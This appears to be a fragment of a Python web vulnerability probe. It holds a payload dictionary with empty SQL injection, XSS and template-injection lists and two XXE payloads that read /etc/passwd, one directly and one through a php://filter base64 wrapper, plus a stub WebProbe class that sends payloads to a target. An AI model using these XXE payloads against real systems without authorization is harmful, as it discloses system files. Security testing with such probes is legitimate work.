payloads = {"sqli": [], "xss": [], "ssti": [], "xxe": ['<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>','<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><foo>&xxe;</foo>']}
class WebProbe:
 def run(self, category, target):
  payloads = self.select_payloads(category)
  response = self._make_request(target, payloads)
  return self._analyze_response(response)
